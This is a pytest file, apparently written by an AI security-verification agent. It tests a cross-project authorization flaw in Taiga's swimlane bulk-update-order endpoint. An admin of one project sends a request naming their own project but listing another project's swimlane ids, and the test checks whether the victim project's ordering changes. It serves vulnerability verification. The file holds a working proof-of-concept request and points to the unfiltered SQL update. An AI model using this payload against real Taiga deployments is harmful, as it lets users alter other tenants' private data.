# -*- coding: utf-8 -*-
# Agent168 TAIGA-C3-VERIFY: swimlane bulk_update_order cross-project reorder.
# Adapted from tests/integration/test_projects.py::test_swimlane_bulk_update_order
# (~2806-2885: POST reverse('swimlanes-bulk-update-order')
#  {"project":..., "bulk_swimlanes":[[id,order],...]} as admin membership)
# and resources_permissions/test_projects_choices_resources.py::
# test_swimlane_action_bulk_update_order (~681-718: owner 204, others 401/403).
# projects/mixins/ordering.py:31-49 checks IsProjectAdmin only on supplied
# project, no validator; projects/services/bulk_update_order.py:234-249
# bulk_update_swimlane_order raw UPDATE ... WHERE tmp.id=projects_swimlane.id
# has NO project_id filter (siblings :93-231 include project_id=$3).
# Prints booleans/status only (AGENT168_RESULTS ...). No ids/names printed.
from django.urls import reverse

from taiga.base.utils import json
from taiga.projects.models import Membership, Swimlane

from .. import factories as f

import pytest
pytestmark = pytest.mark.django_db


def _b_order_ids():
    return list(Swimlane.objects.filter(project_id__isnull=False)
                .filter(name__startswith="B168-")
                .order_by("order").values_list("id", flat=True))


def _orders_by_id(swimlanes):
    out = {}
    for s in swimlanes:
        s.refresh_from_db()
        out[s.pk] = s.order
    return out


def test_agent168_taiga_c3(client):
    attacker = f.UserFactory.create()
    victim = f.UserFactory.create()

    proj_a = f.ProjectFactory.create(owner=attacker, is_private=True,
                                     anon_permissions=[], public_permissions=[])
    proj_b = f.ProjectFactory.create(owner=victim, is_private=True,
                                     anon_permissions=[], public_permissions=[])

    # Attacker: member + is_admin of A only (bulk_update_order_perms =
    # IsProjectAdmin on supplied project A). Not member of B.
    role_a = f.RoleFactory.create(project=proj_a,
                                  permissions=["view_project", "view_us"])
    membership_a = f.MembershipFactory.create(
        project=proj_a, user=attacker, role=role_a, is_admin=True)
    role_b = f.RoleFactory.create(project=proj_b,
                                  permissions=["view_project", "view_us"])
    f.MembershipFactory.create(
        project=proj_b, user=victim, role=role_b, is_admin=True)

    # B swimlanes order [s1,s2,s3] = [1,2,3]; A swimlanes [a1,a2] = [1,2].
    s1 = f.SwimlaneFactory.create(project=proj_b, name="B168-s1", order=1)
    s2 = f.SwimlaneFactory.create(project=proj_b, name="B168-s2", order=2)
    s3 = f.SwimlaneFactory.create(project=proj_b, name="B168-s3", order=3)
    a1 = f.SwimlaneFactory.create(project=proj_a, name="A168-s1", order=1)
    a2 = f.SwimlaneFactory.create(project=proj_a, name="A168-s2", order=2)

    setup_attacker_admin_a = bool(
        Membership.objects.filter(project=proj_a, user=attacker, is_admin=True).exists()
        and membership_a.is_admin)
    setup_attacker_not_member_b = not Membership.objects.filter(
        project=proj_b, user=attacker).exists()
    proj_b.refresh_from_db()
    setup_b_private = bool(proj_b.is_private) and not proj_b.anon_permissions \
        and not proj_b.public_permissions
    b_before = _orders_by_id([s1, s2, s3])
    setup_b_order_123 = (b_before.get(s1.pk) == 1 and b_before.get(s2.pk) == 2
                         and b_before.get(s3.pk) == 3)
    setup_b_ids_before = _b_order_ids()
    setup_b_ids_ok = setup_b_ids_before == [s1.pk, s2.pk, s3.pk]

    client.login(attacker)

    # Direct access to victim B swimlane should be denied (contrast).
    direct_resp = client.get(reverse("swimlanes-detail", kwargs={"pk": s1.pk}))
    direct_b_swimlane_denied = direct_resp.status_code in (403, 404)

    # Main case: admin-of-A supplies project=A (passes IsProjectAdmin)
    # but B swimlane ids in reversed order payload.
    url = reverse("swimlanes-bulk-update-order")
    attack_body = json.dumps({
        "project": proj_a.id,
        "bulk_swimlanes": [[s3.pk, 1], [s2.pk, 2], [s1.pk, 3]],
    })
    attack_resp = client.post(url, attack_body, content_type="application/json")
    status = attack_resp.status_code

    # Readback DB: B orders after attack.
    b_after = _orders_by_id([s1, s2, s3])
    b_ids_after = _b_order_ids()
    b_reordered = bool(
        b_after.get(s3.pk) == 1 and b_after.get(s1.pk) == 3
        and b_ids_after == [s3.pk, s2.pk, s1.pk])
    b_unchanged = bool(b_after == b_before and b_ids_after == [s1.pk, s2.pk, s3.pk])

    # Owner control read: victim (B owner/admin member) GETs B swimlane s3.
    client.login(victim)
    owner_resp = client.get(reverse("swimlanes-detail", kwargs={"pk": s3.pk}))
    owner_read_200 = owner_resp.status_code == 200
    owner_s3_order_is_1 = bool(
        owner_read_200 and getattr(owner_resp, "data", {}).get("order") == 1) \
        if isinstance(getattr(owner_resp, "data", None), dict) else False
    # Fallback parse if DRF .data unavailable/shape differs.
    if not owner_s3_order_is_1 and owner_read_200:
        try:
            parsed = json.loads(owner_resp.content.decode("utf-8"))
            owner_s3_order_is_1 = isinstance(parsed, dict) and parsed.get("order") == 1
        except Exception:
            owner_s3_order_is_1 = False

    # Legit control: A admin reorders own project A swimlanes (reversed).
    client.login(attacker)
    legit_body = json.dumps({
        "project": proj_a.id,
        "bulk_swimlanes": [[a2.pk, 1], [a1.pk, 2]],
    })
    legit_resp = client.post(url, legit_body, content_type="application/json")
    a_after = _orders_by_id([a1, a2])
    a_control_ok = bool(
        legit_resp.status_code == 204
        and a_after.get(a2.pk) == 1 and a_after.get(a1.pk) == 2)

    confirmed_c3 = bool(status == 204 and b_reordered)

    print(
        "AGENT168_RESULTS "
        "setup_attacker_admin_A={} setup_attacker_not_member_B={} "
        "setup_B_private={} setup_b_order_123={} setup_b_ids_ok={} "
        "direct_B_swimlane_denied={} "
        "status={} attack_204={} b_reordered={} b_unchanged={} "
        "owner_read_200={} owner_s3_order_is_1={} "
        "a_control_status={} a_control_ok={} confirmed_C3={}".format(
            setup_attacker_admin_a, setup_attacker_not_member_b,
            setup_b_private, setup_b_order_123, setup_b_ids_ok,
            direct_b_swimlane_denied,
            status, status == 204, b_reordered, b_unchanged,
            owner_read_200, owner_s3_order_is_1,
            legit_resp.status_code, a_control_ok, confirmed_c3,
        ), flush=True)

    # Harness sanity only: setup + legit own-project reorder must work,
    # else cannot distinguish refuted from broken harness.
    assert setup_attacker_admin_a and setup_attacker_not_member_b and setup_b_private
    assert setup_b_order_123 and setup_b_ids_ok
    assert a_control_ok
